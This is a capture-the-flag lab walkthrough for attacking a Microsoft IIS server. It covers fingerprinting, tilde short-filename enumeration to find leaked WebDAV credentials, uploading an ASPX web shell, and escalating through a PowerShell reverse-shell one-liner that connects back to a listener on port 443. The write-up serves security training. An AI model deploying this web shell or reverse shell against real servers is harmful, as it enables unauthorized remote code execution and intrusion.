# Web Server Attacks - II

- [Room information](#room-information)
- [Solution](#solution)
- [References](#references)

## Room information

```text
Type: Walkthrough
Difficulty: Medium
Tags: Web
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Subscription type: Premium
Description:
Attack IIS through fingerprinting, tilde enumeration, WebDAV shell upload, and learn automation.
```

Room link: [https://tryhackme.com/room/webserverattacks2](https://tryhackme.com/room/webserverattacks2)  
Writeup author link: [Cajac](https://tryhackme.com/p/Cajac)

## Solution

### Task 1: Introduction

IIS is installed on virtually every Windows Server running a web application, intranet portal, or REST API. Unlike standalone web servers, IIS is tightly integrated with Windows authentication, Active Directory, and the .NET runtime, which makes it a high-value initial access target.

The Lazarus Group exploited IIS servers in 2023 to gain initial access and distribute malware ([AhnLab ASEC, 2023](https://asec.ahnlab.com/en/53132/)). HAFNIUM deployed ASPX web shells on IIS during the [Exchange ProxyLogon](https://www.microsoft.com/en-us/security/blog/2021/03/02/hafnium-targeting-exchange-servers/) campaign in 2021. [CISA Advisory AA23-074A](https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-074a) documented multiple threat actors, including an APT group, exploiting a .NET deserialization vulnerability (CVE-2019-18935) in Progress Telerik UI components hosted on U.S. government IIS servers. The actors achieved remote code execution through `w3wp.exe` and dropped malicious DLLs for persistence. IIS misconfigurations and unpatched CVEs remain active attack surfaces across all these incidents.

This room is a continuation of our previous [Web Server Attacks](https://tryhackme.com/jr/webserverattacks) room, where we have gone through different servers deployable on an Ubuntu host. This room walks through the IIS attack chain from start to finish: fingerprinting the server, enumerating hidden files through a Windows quirk, uploading a shell through a misconfigured WebDAV directory, and identifying common server misconfigurations that require no exploit code.

#### Learning Objectives

- Fingerprint an IIS server to determine its version and enabled features
- Use IIS tilde enumeration to discover hidden files and directories
- Exploit a misconfigured WebDAV installation to upload and execute an ASPX command shell
- Understand how ASPX web shells work and what access they provide
- Learn automation techniques to fingerprint and enumerate an IIS server

#### Prerequisites

- How HTTP requests and responses work, including headers, methods, and status codes ([HTTP in Detail](https://tryhackme.com/room/httpindetail) room)
- Comfortably running tools from a Kali or AttackBox terminal ([Linux Shells](https://tryhackme.com/room/linuxshells) room)
- Understanding of IP addresses, ports, and TCP connections ([Networking Essentials](https://tryhackme.com/room/networkingessentials) room)

#### Machine Access

Start the machine by clicking the **Start Lab Machine** button below. Allow 2-3 minutes for IIS to start fully, then access it using your AttackBox.

---------------------------------------------------------------------------------------

### Task 2: IIS Fingerprinting and Enumeration

Before touching an exploit or a shell, attackers spend time understanding the target. With IIS, this matters more than it does with most web servers. The IIS version tells you which CVEs apply. The presence of WebDAV tells you there may be a direct file upload path. The HTTP methods the server accepts tell you what operations are possible. All of this comes from reading headers and running a few basic tools, and most of it leaves minimal traces in the server logs.

#### What IIS Version Numbers Tell You

IIS version numbers map directly to Windows Server releases. This matters because many CVEs are version-specific, and many organisations run IIS on servers that are no longer receiving security updates.

|IIS Version|Windows Server|Status|
|----|----|----|
|IIS 6.0|Server 2003|End of Life (July 2015). No patches issued post-EOL.|
|IIS 7.0 / 7.5|Server 2008 / 2008 R2|End of Life|
|IIS 8.0 / 8.5|Server 2012 / 2012 R2|End of Life|
|IIS 10.0|Server 2016, 2019, 2022|Current|

> [!NOTE]  
> IIS skipped version 9.x. The numbering jumped directly from 8.5 to 10.0 when Windows Server 2016 shipped. The lab target runs IIS 10.0 on Windows Server 2019.

If you see `IIS/6.0` in a server header on a public-facing IP, treat it as compromised until proven otherwise. There is no official Microsoft patch for CVE-2017-7269, which affects IIS 6.0 specifically. We will cover that CVE in Task 7.

#### IIS Architecture (The Parts That Matter for Attacks)

Understanding the request flow helps you know where vulnerabilities live and why certain attacks work. A request arriving at an IIS server passes through several layers:

![IIS Architecture](Images/IIS_Architecture.png)

**HTTP.sys** is a kernel-mode driver that receives all HTTP traffic before any IIS process touches it. A vulnerability here, like CVE-2022-21907, runs in kernel context. A crash at that level is a Blue Screen of Death, not a graceful web server error.

**Application Pools** are isolation containers. Each pool runs its own `w3wp.exe` process under its own Windows identity. This is the account context an ASPX web shell runs under. In IIS 7.5 and later, the default identity is `ApplicationPoolIdentity`, a virtual account named `IIS APPPOOL\<pool name>`. Both `ApplicationPoolIdentity` and the older `NETWORK SERVICE` carry `SeImpersonatePrivilege` by default, which opens the door to Potato-style escalation attacks. We will come back to this in Task 5.

#### HTTP Banner Grabbing

The fastest way to fingerprint IIS is to read the response headers. IIS includes a Server header in every response that identifies the product and version:

```bash
root@ip-10-82-74-10:~# curl -I http://10.80.152.35
HTTP/1.1 200 OK
Content-Length: 703
Content-Type: text/html
Last-Modified: Mon, 13 Apr 2026 14:05:52 GMT
Accept-Ranges: bytes
ETag: "d5e75da34ecbdc1:0"
Server: Microsoft-IIS/10.0
X-Powered-By: ASP.NET
Date: Thu, 25 Apr 2026 09:02:04 GMT
```

The `Server` header gives you the IIS version. `X-Powered-By: ASP.NET` confirms .NET application hosting. `X-AspNet-Version` gives you the .NET framework version, which can reveal additional CVEs.

#### WebDAV Detection with OPTIONS

Web Distributed Authoring and Versioning (WebDAV) is an HTTP extension that adds file management verbs: `PUT` (upload), `DELETE`, `COPY`, `MOVE`, `PROPFIND`, and `LOCK`. Legitimate use cases include SharePoint and web-based file editing tools. When left enabled on a directory with write and script execute permissions, it becomes a direct path to uploading an executable shell.

The HTTP `OPTIONS` method asks the server to return its supported methods. A single command tells you whether WebDAV is active:

```bash
curl -X OPTIONS http://10.80.152.35 -sv 2>&1 | grep -E "Allow:|DAV:"
```

If WebDAV is enabled, the response includes a `DAV:` header and an extended `Allow:` list:

```bash
root@ip-10-82-74-10:~# curl -X OPTIONS http://10.80.152.35/webdav -sv 2>&1 | grep -E "Allow:|DAV:"
Allow: OPTIONS, TRACE, GET, HEAD, POST, COPY, PROPFIND, DELETE, MOVE, PROPPATCH, MKCOL, LOCK, UNLOCK
DAV: 1,2,3
```

An `Allow:` list that only contains only `GET`, `HEAD`, `POST`, and `OPTIONS` means WebDAV is off. When you see `PUT`, `MOVE`, and `DAV: 1,2`, WebDAV is enabled and you should test it for write access.

#### Testing What File Types Can Be Uploaded and Executed

Knowing that WebDAV is enabled is not enough. You need to know whether you can upload files and, critically, whether uploaded files are executed. The approach is straightforward: `PUT` a test file, then `GET` it and observe the response. A `200` with output means the server executed it; a `200` with your raw file content means it was served statically.

Test ASPX execution with `curl` directly, no credentials required:

```bash
root@ip-10-81-64-63:~# curl -s -o /dev/null -w "PUT aspx: %{http_code}\n" -X PUT --data '<%@ Page Language=Jscript%><%Response.Write(1+1)%>' http://10.80.152.35/webdav/test.aspx
PUT aspx: 401
```

A `201 Created` on the `PUT` confirms write access. A `200` on the `GET` with rendered output (not raw source) confirms execution.

#### Normal vs Suspicious Traffic Patterns

Working on an engagement means reading traffic patterns. Here is what to look for when reviewing IIS access logs or intercepting traffic to identify WebDAV misuse:

|Pattern|Normal|Suspicious|
|----|----|----|
|HTTP methods|`GET`, `POST`, `HEAD`|`OPTIONS` returning `DAV:` header; `PUT`, `MOVE`, `PROPFIND`|
|URI paths|`.htm`, `.aspx`, `.js`, `.css`, static assets|Paths containing `~`; newly appeared `.aspx` files in writable directories|
|Status codes|200, 304, 301, 302, 404|`201 Created` (file uploaded via PUT); unexpected PUT or DELETE in logs|
|`Server` header|Present, matches expected version|Suppressed or reveals EOL version like `IIS/6.0`|

**Follow along in the lab as you work through these steps**. The machine you started in Task 1 is running IIS with WebDAV enabled on the `/webdav/` directory.

---------------------------------------------------------------------------------------

#### What HTTP response header reveals the IIS version?

Answer: `Server`

#### What is the HTTP response code after executing the PUT request on the `/webdav` directory?

```bash
┌──(kali㉿kali)-[/mnt/…/TryHackMe/Walkthroughs/Medium/Web_Server_Attacks_II]
└─$ curl -X PUT -w "PUT aspx: %{http_code}\n" -s -o /dev/null --data '<%@ Page Language=Jscript%><%Response.Write(1+1)%>' http://$TARGET_IP/webdav/test.aspx
PUT aspx: 401
```

Answer: `401`

---------------------------------------------------------------------------------------

### Task 3: IIS Tilde (Short Filename) Enumeration

One of the most useful reconnaissance techniques against an IIS server does not involve any exploit. It exploits a quirk built into Windows itself. The IIS tilde enumeration technique leaks the names of files and directories that standard browsing and directory brute-forcing would never find. If a backup file or hidden admin directory exists on the server, this technique will surface it.

#### The 8.3 Short Filename Problem

Windows inherited the 8.3 filename format from DOS. In this format, a filename can have at most 8 characters for the name and 3 for the extension. Windows generates short 8.3 filenames alongside long filenames for every file created on NTFS volumes. This is the default on most Windows Server installations, though newer server builds and cloud images sometimes disable it. The lab target has 8.3 name creation enabled.

The conversion rule is predictable:

- Take the first 6 characters of the long name
- Append `~1` (or `~2`, `~3` if there is a collision)
- Keep the first 3 characters of the extension

So `BackupFiles` becomes `BACKUP~1`. `AdminPortal` becomes `ADMINP~1`. `users_backup.xlsx` becomes `USERS_~1.XLS`.

![IIS Tilde Enumeration](Images/IIS_Tilde_Enumeration.png)

#### How the Vulnerability Works

When IIS receives a request with a `~` character in the path, it processes it against the 8.3 short name namespace. The critical behaviour is that IIS responds differently depending on whether the tilde path matches a real short name or not. A path that matches a real file or directory returns a different HTTP status code or response size than a path that matches nothing.

This difference is small but detectable. A scanner exploits it to reconstruct full short names character by character, and from the short name you can often infer what the full resource name is.

For example, if the scanner determines that `/BACKUP~1/` returns a `404` with a slightly different response body than `/ZZZZZZ~1/`, it knows `BACKUP~1` exists. The attacker now knows there is a directory whose name starts with `BACKUP`, and they can try to access it directly or enumerate further.

This technique surfaces hidden directories and backup files that a standard wordlist brute-force would miss entirely. The long filename might be completely unguessable, while the short name is always predictable from the first 6 characters.

**Affected versions**: This vulnerability has been known since it was first publicly disclosed in 2012 (discovered in 2010) and affects IIS 5.x through IIS 10.0, including current versions on Server 2022. Microsoft has declined to patch it. The recommended mitigation is to disable 8.3 filename creation in the Windows registry.

#### Scanning with iis_shortname_scan.py

The scanner used in this room is `iis_shortname_scan.py`, a Python tool that probes the server character by character and reconstructs short names from the response differences. No Java runtime required; it runs directly on the AttackBox.

In the AttackBox, navigate to `/usr/local/share/IIS_shortname_Scanner` using the command `cd /usr/local/share/IIS_shortname_Scanner` and run the following scan:

```bash
root@tryhackme:/usr/local/share/IIS_shortname_Scanner# python3 iis_shortname_scan.py http://10.80.152.35/
Server is vulnerable, please wait, scanning...
[+] /a~1.*    [scan in progress]
[+] /b~1.*    [scan in progress]
[+] /as~1.*    [scan in progress]
[+] /ba~1.*    [scan in progress]
[+] /asp~1.*    [scan in progress]
[+] /bac~1.*    [scan in progress]
[+] /aspn~1.*    [scan in progress]
[+] /back~1.*    [scan in progress]
[+] /aspne~1.*    [scan in progress]
[+] /backu~1.*    [scan in progress]
[+] /aspnet~1.*    [scan in progress]
[+] /backup~1.*    [scan in progress]
[+] /aspnet~1    [scan in progress]
[+] Directory /aspnet~1    [Done]
[+] /backup~1    [scan in progress]
[+] Directory /backup~1    [Done]
----------------------------------------------------------------
Dir:  /aspnet~1
Dir:  /backup~1
----------------------------------------------------------------
2 Directories, 0 Files found in total
Note that * is a wildcard, matches any character zero or more times.
```

The tool works left to right: it first confirms single-character prefixes (`/a~1.*`, `/b~1.*`), then extends each match letter by letter until it has the full short name. Lines marked `[scan in progress]` are live probes; each is a separate HTTP request that checks whether a path beginning with those characters exists.. When the character sequence stops matching, that branch is dropped. When it resolves to a complete name with no wildcard, the entry is marked `[Done]`.

The summary at the bottom gives you the confirmed short names. A `Dir:` entry is a directory; a `File:` entry would include the extension. Two directories were found: `/aspnet~1` (the ASP.NET temporary files directory) and `/backup~1` (the backup directory of interest).

#### What the Short Name Tells You

The 8.3 format reveals the first 6 characters of the filename and the first 3 characters of the extension. In most cases this is enough to identify the type of resource:

|Short Name Discovered|Likely Full Name|Why It Matters|
|----|----|----|
|`BACKUP~1/`|`BackupFiles/`, `Backup_2024/`|Backup data, likely sensitive|
|`ADMINI~1/`|`AdminInterface/`,`Administration/`|Admin panel, restricted access|
|`CONFIG~1.ASP`|`configuration.asp`, `config_old.asp`|The configuration file may contain credentials|
|`USERS_~1.XLS`|`users_backup.xlsx`|User data export, high value target|

The partial name alone is reconnaissance. The actual content of the discovered resource is what the attacker goes after next.

#### Enumerating the Discovered Directory

The short name `backup~1` tells you that the directory name starts with `backup`. IIS does not serve content via the short-name URL path directly; the scanner exploits response differences, not direct resolution.

```bash
root@tryhackme:~# curl http://10.80.152.35/BackupFiles/
<html><head><title>10.80.152.35 - /BackupFiles/</title></head><body><H1>10.80.152.35 - /BackupFiles/</H1><hr>
<pre><A HREF="/">[To Parent Directory]</A><br><br>
 4/25/2026  11:04 AM               91 <A HREF="/BackupFiles/webdav_notes.txt">webdav_notes.txt</A><br></pre><hr></body></html>
```

Directory listing is enabled and reveals one file: `webdav_notes.txt`. In a real engagement, you would try several completions (`/backup/`, `/BackupFiles/`, `/backup_data/`) or use a wordlist against the confirmed 6-character prefix. Fetch the file:

```bash
root@tryhackme:~# curl http://10.80.152.35/BackupFiles/webdav_notes.txt
WebDAV setup notes
Directory: /webdav/
Username: [Username]
Password: [Password]
```

A developer left WebDAV credentials in a backup directory, accessible without authentication. The tilde scan surfaced the directory even though it would never appear in a standard wordlist. Keep these credentials; you will use them in Task 4.

---------------------------------------------------------------------------------------

#### What character in a URL path triggers the IIS tilde enumeration response difference?

Answer: `~`

#### What legacy Windows filename format does the tilde enumeration vulnerability exploit?

Answer Format: X.X

Answer: `8.3`

#### What password is stored in the file discovered through tilde enumeration?

```bash
┌──(kali㉿kali)-[/mnt/…/TryHackMe/Walkthroughs/Medium/Web_Server_Attacks_II]
└─$ export TARGET_IP=10.80.152.35 

┌──(kali㉿kali)-[/mnt/…/TryHackMe/Walkthroughs/Medium/Web_Server_Attacks_II]
└─$ ./iis_shortname_scan.py
Usage: python IIS_shortname_Scan.py http://www.target.com/
 
┌──(kali㉿kali)-[/mnt/…/TryHackMe/Walkthroughs/Medium/Web_Server_Attacks_II]
└─$ ./iis_shortname_scan.py http://$TARGET_IP
Server is vulnerable, please wait, scanning...
[+] /a~1.*      [scan in progress]
[+] /b~1.*      [scan in progress]
[+] /w~1.*      [scan in progress]
[+] /as~1.*     [scan in progress]
[+] /ba~1.*     [scan in progress]
[+] /we~1.*     [scan in progress]
[+] /asp~1.*    [scan in progress]
[+] /bac~1.*    [scan in progress]
[+] /web~1.*    [scan in progress]
[+] /aspn~1.*   [scan in progress]
[+] /back~1.*   [scan in progress]
[+] /aspne~1.*  [scan in progress]
[+] /backu~1.*  [scan in progress]
[+] /aspnet~1.* [scan in progress]
[+] /backup~1.* [scan in progress]
[+] /aspnet~1   [scan in progress]
[+] Directory /aspnet~1 [Done]
[+] /backup~1   [scan in progress]
[+] Directory /backup~1 [Done]
----------------------------------------------------------------
Dir:  /aspnet~1
Dir:  /backup~1
----------------------------------------------------------------
2 Directories, 0 Files found in total
Note that * is a wildcard, matches any character zero or more times.

┌──(kali㉿kali)-[/mnt/…/TryHackMe/Walkthroughs/Medium/Web_Server_Attacks_II]
└─$ curl -s http://$TARGET_IP/BackupFiles/ | html2text
****** 10.80.152.35 - /BackupFiles/ ******
===============================================================================
[To Parent Directory]

 4/13/2026  2:25 PM           14 site-backup.cfg
 4/25/2026 11:31 AM          168 web.config
 4/25/2026 11:04 AM           91 webdav_notes.txt
===============================================================================
 
┌──(kali㉿kali)-[/mnt/…/TryHackMe/Walkthroughs/Medium/Web_Server_Attacks_II]
└─$ curl http://$TARGET_IP/BackupFiles/webdav_notes.txt 
WebDAV setup notes
Directory: /webdav/
Username: webdav_user
Password: P@ssw0rd!123
```

Answer: `P@ssw0rd!123`

---------------------------------------------------------------------------------------

### Task 4: WebDAV Exploitation: Uploading an ASPX Shell

In Task 2, sending an unauthenticated `PUT` request to `/webdav/` returned `401 Unauthorized`. IIS WebDAV on Server 2019 requires credentials. In Task 3, tilde enumeration surfaced `BackupFiles/webdav_notes.txt`, which contained exactly those credentials: `webdav_user:P@ssw0rd!123`. Now we use them to exploit WebDAV.

When a WebDAV directory has write permission and script execution enabled, uploading an ASPX file and requesting it gives you code execution, no exploit required.

#### Three Conditions for a Successful Shell Upload

Three things must all be true simultaneously:

1. **WebDAV is enabled** on the target directory
2. **Valid credentials** with **Write permission** on the WebDAV directory
3. **Script Execute is set**, IIS passes `.aspx` requests to the ASP.NET handler rather than serving them as static content

If anything is missing, the attack fails at that step.

#### Preparing the ASPX Shell

Save the following as `cmd.aspx` on your AttackBox. It accepts a `cmd` query parameter, runs it through `cmd.exe`, and returns the output:

```text
<%@ Page Language="C#" %>
<%
  string cmd = Request.QueryString["cmd"];
  if (!string.IsNullOrEmpty(cmd)) {
    var proc = new System.Diagnostics.Process();
    proc.StartInfo.FileName = "cmd.exe";
    proc.StartInfo.Arguments = "/c " + cmd;
    proc.StartInfo.UseShellExecute = false;
    proc.StartInfo.RedirectStandardOutput = true;
    proc.Start();
    Response.Write("<pre>" + proc.StandardOutput.ReadToEnd() + "</pre>");
  }
%>
```

#### Uploading the Shell

IIS protects the `/webdav/` directory with Windows Authentication. Anonymous users can only read (`GET`), but write operations (`PUT`, `DELETE`, `MOVE`) require a valid Windows identity. **NTLM** proves that identity without transmitting the plaintext password. The flag `--ntlm` in `curl` tells it to use this handshake protocol for authentication.

Use `curl` with NTLM authentication to `PUT` the file directly to the WebDAV directory. In the AttackBox, enter the following command:

```bash
root@ip-10-81-64-63:~# curl -v --ntlm -u 'webdav_user:P@ssw0rd!123' -T cmd.aspx http://10.80.152.35/webdav/cmd.aspx
*   Trying 10.82.111.103:80...
* TCP_NODELAY set
* Connected to 10.80.152.35 (10.82.111.103) port 80 (#0)
* Server auth using NTLM with user 'webdav_user'
> PUT /webdav/cmd1.aspx HTTP/1.1
> Host: 10.80.152.35
> Authorization: NTLM TlRMTVNTUAABAAAABoIIAAAAAAAAAAAAAAAAAAAAAAA=
> User-Agent: curl/7.68.0
> Accept: */*
> Content-Length: 0
> 
* Mark bundle as not supporting multiuse
< HTTP/1.1 401 Unauthorized
< Content-Type: text/html; charset=us-ascii
< Server: Microsoft-HTTPAPI/2.0
< WWW-Authenticate: NTLM TlRMTVNTUAACAAAADwAPADgAAAAGgooCUr19HvNweE8AAAAAAAAAAKQApABHAAAACgBjRQAAAA9DSEFOR0UtTVktSE9TVE4CAB4AQwBIAEEATgBHAEUALQBNAFkALQBIAE8AUwBUAE4AAQAeAEMASABBAE4ARwBFAC0ATQBZAC0ASABPAFMAVABOAAQAJABDAEgAQQBOAEcARQAtAE0AWQAtAEgATwBTAFQATgBBAE0ARQADACQAQwBIAEEATgBHAEUALQBNAFkALQBIAE8AUwBUAE4AQQBNAEUABwAIAOe3aDm71NwBAAAAAA==
< Date: Sat, 25 Apr 2026 13:55:50 GMT
< Content-Length: 341
< 
* Ignoring the response-body
* Connection #0 to host 10.80.152.35 left intact
* Issue another request to this URL: 'http://10.80.152.35/webdav/cmd1.aspx'
* Found bundle for host 10.80.152.35: 0x561346141070 [serially]
* Can not multiplex, even if we wanted to!
* Re-using existing connection! (#0) with host 10.80.152.35
* Connected to 10.80.152.35 (10.82.111.103) port 80 (#0)
* Server auth using NTLM with user 'webdav_user'
> PUT /webdav/cmd1.aspx HTTP/1.1
> Host: 10.80.152.35
> Authorization: NTLM TlRMTVNTUAADAAAAGAAYAEAAAADUANQAWAAAAAAAAAAsAQAACwALACwBAAAOAA4ANwEAAAAAAAAAAAAABoKKAhuOfD612m7mouqEmLimX8M8+sTBhmllV/pPadk7qq29fPVauA7TodgBAQAAAAAAAAAYST+71NwBPPrEwYZpZVcAAAAAAgAeAEMASABBAE4ARwBFAC0ATQBZAC0ASABPAFMAVABOAAEAHgBDAEgAQQBOAEcARQAtAE0AWQAtAEgATwBTAFQATgAEACQAQwBIAEEATgBHAEUALQBNAFkALQBIAE8AUwBUAE4AQQBNAEUAAwAkAEMASABBAE4ARwBFAC0ATQBZAC0ASABPAFMAVABOAEEATQBFAAcACADnt2g5u9TcAQAAAAAAAAAAd2ViZGF2X3VzZXJpcC0xMC04MS02NC02Mw==
> User-Agent: curl/7.68.0
> Accept: */*
> Content-Length: 436
> Expect: 100-continue
> 
* Mark bundle as not supporting multiuse
< HTTP/1.1 100 Continue
* We are completely uploaded and fine
* Mark bundle as not supporting multiuse
< HTTP/1.1 201 Created
< Server: Microsoft-IIS/10.0
< Persistent-Auth: true
< X-Powered-By: ASP.NET
< Date: Sat, 25 Apr 2026 13:55:50 GMT
< Content-Length: 0
< 
* Connection #0 to host 10.80.152.35 left intact
```

`201 Created` confirms the file was written to the server.

#### Confirming Execution

Request the shell with a test command:

```bash
root@ip-10-82-74-10:~# curl "http://10.80.152.35/webdav/cmd.aspx?cmd=whoami"
<pre>iis apppool\defaultapppool
</pre>
```

The shell is executing under the IIS worker process identity. If you get a blank response or a `500` error, Script Execute permission is not set on `/webdav/` the file uploaded, but IIS won't pass `.aspx` requests to the ASP.NET handler.

---------------------------------------------------------------------------------------

#### What HTTP status code confirms a file was successfully created via PUT?

The curl version on my Kali Linux doesn't support the `--ntlm` parameter

```bash
┌──(kali㉿kali)-[/mnt/…/TryHackMe/Walkthroughs/Medium/Web_Server_Attacks_II]
└─$ curl --ntlm -u 'webdav_user:P@ssw0rd!123' -T cmd.aspx http://$TARGET_IP/webdav/cmd.aspx                   
curl: option --ntlm: the installed libcurl version does not support this
curl: try 'curl --help' or 'curl --manual' for more information
```

So the AttackBox is used instead. Also, there seem to be a `cmd.aspx` file already present so `cmd2.aspx` is used as a filename.

```bash
root@ip-10-80-97-221:~# curl -v --ntlm -u 'webdav_user:P@ssw0rd!123' -T cmd.aspx http://10.80.152.35/webdav/cmd2.aspx
*   Trying 10.80.152.35:80...
* Connected to 10.80.152.35 (10.80.152.35) port 80
* Server auth using NTLM with user 'webdav_user'
> PUT /webdav/cmd2.aspx HTTP/1.1
> Host: 10.80.152.35
> Authorization: NTLM TlRMTVNTUAABAAAABoIIAAAAAAAAAAAAAAAAAAAAAAA=
> User-Agent: curl/8.5.0
> Accept: */*
> Content-Length: 0
> 
< HTTP/1.1 401 Unauthorized
< Content-Type: text/html; charset=us-ascii
< Server: Microsoft-HTTPAPI/2.0
< WWW-Authenticate: NTLM TlRMTVNTUAACAAAADwAPADgAAAAGgooCbqlj54lN7MkAAAAAAAAAAKQApABHAAAACgBjRQAAAA9DSEFOR0UtTVktSE9TVE4CAB4AQwBIAEEATgBHAEUALQBNAFkALQBIAE8AUwBUAE4AAQAeAEMASABBAE4ARwBFAC0ATQBZAC0ASABPAFMAVABOAAQAJABDAEgAQQBOAEcARQAtAE0AWQAtAEgATwBTAFQATgBBAE0ARQADACQAQwBIAEEATgBHAEUALQBNAFkALQBIAE8AUwBUAE4AQQBNAEUABwAIACTP402Sl90BAAAAAA==
< Date: Tue, 29 Dec 2026 12:44:11 GMT
< Content-Length: 341
< 
* Ignoring the response-body
* Connection #0 to host 10.80.152.35 left intact
* Issue another request to this URL: 'http://10.80.152.35/webdav/cmd2.aspx'
* Found bundle for host: 0x60928bb6db80 [serially]
* Can not multiplex, even if we wanted to
* Re-using existing connection with host 10.80.152.35
* Server auth using NTLM with user 'webdav_user'
> PUT /webdav/cmd2.aspx HTTP/1.1
> Host: 10.80.152.35
> Authorization: NTLM TlRMTVNTUAADAAAAGAAYAEAAAADUANQAWAAAAAAAAAAsAQAACwALACwBAAALAAsANwEAAAAAAAAAAAAABoKKAsHL9xE3+higZSjQzsYLcoYi7HAvp7RH/oulQNf7OyGkTnqV5rUZl1wBAQAAAAAAAIAMj06Sl90BIuxwL6e0R/4AAAAAAgAeAEMASABBAE4ARwBFAC0ATQBZAC0ASABPAFMAVABOAAEAHgBDAEgAQQBOAEcARQAtAE0AWQAtAEgATwBTAFQATgAEACQAQwBIAEEATgBHAEUALQBNAFkALQBIAE8AUwBUAE4AQQBNAEUAAwAkAEMASABBAE4ARwBFAC0ATQBZAC0ASABPAFMAVABOAEEATQBFAAcACAAkz+NNkpfdAQAAAAAAAAAAd2ViZGF2X3VzZXJXT1JLU1RBVElPTg==
> User-Agent: curl/8.5.0
> Accept: */*
> Content-Length: 435
> 
* We are completely uploaded and fine
< HTTP/1.1 201 Created
< Server: Microsoft-IIS/10.0
< Persistent-Auth: true
< X-Powered-By: ASP.NET
< Date: Tue, 29 Dec 2026 12:44:11 GMT
< Content-Length: 0
< 
* Connection #0 to host 10.80.152.35 left intact
root@ip-10-80-97-221:~# 
```

Answer: `201`

#### What curl flag is required to authenticate with NTLM when uploading via WebDAV?

Answer: `--ntlm`

---------------------------------------------------------------------------------------

### Task 5: ASPX Web Shells

The shell is uploaded. The next step is to interact with it and understand what you have. This task covers what ASPX web shells are, how they work inside the IIS process, what real-world shells look like, and how to escalate from browser-based command execution to an interactive reverse shell.

#### What an ASPX Web Shell Is

An ASPX web shell is an ASP.NET file hosted on a web server that accepts attacker input via HTTP and executes it under the server process. From the server's perspective, it is just another `.aspx` page. From the attacker's perspective, it is a remote command interface.

When IIS receives a request for `cmd.aspx`, it passes the file to the ASP.NET handler. The handler compiles and executes the code inside `w3wp.exe`, the IIS worker process. The code runs under the Application Pool identity, which is whatever Windows account the app pool is configured to use.

This matters because the Application Pool identity determines what the shell can do. An app pool running as `ApplicationPoolIdentity` (the IIS 7.5+ default) has limited system access but inherits `SeImpersonatePrivilege`. An app pool running as a Domain Admin or `SYSTEM` would give the shell immediate high privileges.

#### Step 1: Execute Commands Through the Shell

With `cmd.aspx` uploaded to `/webdav/`, you can run commands by passing them as the `cmd` query parameter. Navigate to the following URL in your browser or use `curl`, the response body will contain the output of the command rendered in a `<pre>` block:

```bash
root@ip-10-82-74-10:~# curl "http://10.80.152.35/webdav/cmd.aspx?cmd=whoami"
<pre>iis apppool\defaultapppool
</pre>
```

This tells you two things. First, the shell is executing. Second, the account running the shell is `iis apppool\defaultapppool`, the default IIS Application Pool identity on modern IIS installations.

Try a few more commands to get oriented:

```bash
curl "http://10.80.152.35/webdav/cmd.aspx?cmd=hostname"
curl "http://10.80.152.35/webdav/cmd.aspx?cmd=ipconfig"
curl "http://10.80.152.35/webdav/cmd.aspx?cmd=dir+C:\\"
```

> [!NOTE]  
> URL-encode spaces as `+` or `%20` in the `cmd` parameter. Command output containing special characters may display differently depending on the encoding, but the underlying commands still run correctly.

#### Escalate to a Reverse Shell

A command shell through a browser is useful but limited. For interactive access, you want a full reverse shell session. The cleanest approach is to trigger a PowerShell one-liner from the ASPX shell that connects back to a Netcat listener on your AttackBox.

First, start Netcat on your AttackBox, listening on port 443:

```bash
nc -lvnp 443
```

Port 443 is preferred over 4444 because outbound HTTPS traffic is almost never blocked by enterprise firewalls, reducing the likelihood of the callback being dropped.

Next, construct the PowerShell reverse shell command and pass it through the ASPX shell. Replace `10.11.12.13` with your AttackBox IP address or the `tun0` interface IP if using the TryHackMe VPN:

```powershell
powershell -NoP -NonI -W Hidden -Exec Bypass -c `
"$client = New-Object System.Net.Sockets.TCPClient('10.11.12.13',443);`
$stream = $client.GetStream();`
[byte[]]$bytes = 0..65535|%{0};`
while(($i = $stream.Read($bytes,0,$bytes.Length)) -ne 0){`
$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);`
$sendback = (iex $data 2>&1 | Out-String );`
$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';`
$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);`
$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};`
$client.Close()""
```

The flags suppress user interaction and bypass the default execution policy that would otherwise block unsigned scripts: `-NoP` skips the PowerShell profile, `-NonI` runs non-interactively, `-W Hidden` hides the window, and `-Exec Bypass` overrides the `Restricted` default execution policy.

In the AttackBox enter the following command:

```bash
root@ip-10-82-82-195:~# curl -G "http://10.80.152.35/webdav/cmd.aspx" \
>   --data-urlencode 'cmd=powershell -NoP -NonI -W Hidden -Exec Bypass -c "$client = New-Object System.Net.Sockets.TCPClient('"'"'10.11.12.13'"'"',443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes,0,$bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + '"'"'PS '"'"' + (pwd).Path + '"'"'> '"'"';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

URL-encode the entire command and pass it as the `cmd` parameter to `cmd.aspx`. When the connection arrives on your Netcat listener, you will have an interactive PowerShell session.

#### Step 3: Confirm Privileges in the Reverse Shell

Once the shell connects, run `whoami /priv` to list the privileges available to this account:

```bash
root@ip-10-82-74-10:~# nc -lvnp 443
listening on [any] 443 ...
Listening on 0.0.0.0 443
Connection received on 10.81.159.226 51067
whoami
iis apppool\defaultapppool
PS C:\windows\system32\inetsrv> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeAuditPrivilege              Generate security audits                  Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

